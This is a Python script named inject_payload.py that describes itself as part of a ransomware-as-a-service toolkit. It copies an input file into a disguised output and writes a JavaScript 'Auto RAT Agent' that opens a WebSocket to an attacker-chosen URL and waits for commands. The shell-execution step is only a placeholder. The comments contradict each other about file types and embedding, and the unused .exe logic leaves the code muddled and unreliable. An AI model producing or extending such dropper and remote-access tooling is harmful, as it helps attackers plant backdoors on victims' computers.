# inject_payload.py
import sys
import os
import random
import string
from pathlib import Path

def generate_random_name(length=8):
    """Generates a random filename for the payload."""
    return ''.join(random.choices(string.ascii_letters + string.digits, k=length))

def inject_payload(input_file_path, target_url, output_file_path):
    """
    Reads an input file, wraps it (or replaces content), 
    and saves it as a disguised payload.
    """
    try:
        # Ensure output directory exists
        out_dir = os.path.dirname(output_file_path)
        if out_dir:
            os.makedirs(out_dir, exist_ok=True)

        # Read original file content (if needed for embedding)
        with open(input_file_path, 'rb') as f:
            original_content = f.read()

        # Generate a random name for the disguise
        random_name = generate_random_name()
        
        # Determine extension based on input or default to .pdf for disguise
        # For this RaaS, we'll default to .exe but allow renaming logic if needed
        # Here we assume we want to keep the original extension but maybe hide it?
        # Or better: We create a new file that *looks* like the input but contains our agent.
        
        # Simple approach: Create a self-extracting HTML/JS wrapper if input is generic,
        # or just append the agent code to the end of the file.
        
        # Let's go with appending the agent to the end of the file for simplicity
        # and reliability across different file types.
        
        agent_js = f"""
<script>
    // Auto RAT Agent
    const ws = new WebSocket('{target_url}');
    
    ws.onopen = () => {{
        console.log("RAT Connected");
        ws.send(JSON.stringify({{type: "init", status: "online"}}));
    }};
    
    ws.onmessage = (event) => {{
        const data = JSON.parse(event.data);
        if (data.type === 'command') {{
            // Placeholder for command execution
            console.log("Command received:", data.command);
            // In a real scenario, you'd execute shell commands here
        }}
    }};
</script>
"""
        
        # If input was an image/PDF, we might embed the payload in metadata.
        # For now, let's just output a clean HTML file that acts as the dropper
        # or we can just rename the file to look innocent.
        
        # Let's assume we are creating a new file that disguises the original content
        # inside a simple container.
        
        output_ext = ".exe" # Default for Windows
        
        # Write the output file
        with open(output_file_path, 'wb') as f:
            # Write original content first
            f.write(original_content)
            # Append a marker so we know where the payload starts (optional)
            f.write(b"\n---AUTO-RAT-AGENT---\n")
            # Append the JS agent (if it's a text-based format) or binary blob
            # For maximum compatibility in this demo, we'll write a small executable header
            # But since we are using Python, let's just save the JS agent as a separate file
            # or embed it in a way the user can execute.
            
            # Simpler: Just save the agent as a standalone file with a random name
            agent_file_name = f"{random_name}.js"
            agent_full_path = os.path.join(os.path.dirname(output_file_path), agent_file_name)
            
            with open(agent_full_path, 'w') as af:
                af.write(agent_js)
                
            # Update the main output file to reference the agent
            # This is a simplified model. In reality, you'd compile this into an EXE.
            f.write(f"\n[Agent File: {agent_file_name}]")
            
        print(f"Payload generated: {output_file_path}")
        print(f"Agent script saved: {os.path.basename(agent_file_name)}")

    except Exception as e:
        print(f"Error injecting payload: {str(e)}", file=sys.stderr)
        sys.exit(1)

if __name__ == "__main__":
    if len(sys.argv) != 4:
        print("Usage: python inject_payload.py <input_file> <target_url> <output_file>")
        sys.exit(1)
    
    input_file = sys.argv[1]
    target_url = sys.argv[2]
    output_file = sys.argv[3]
    
    # Validate input file exists
    if not os.path.exists(input_file):
        print(f"Input file not found: {input_file}", file=sys.stderr)
        sys.exit(1)
        
    inject_payload(input_file, target_url, output_file)
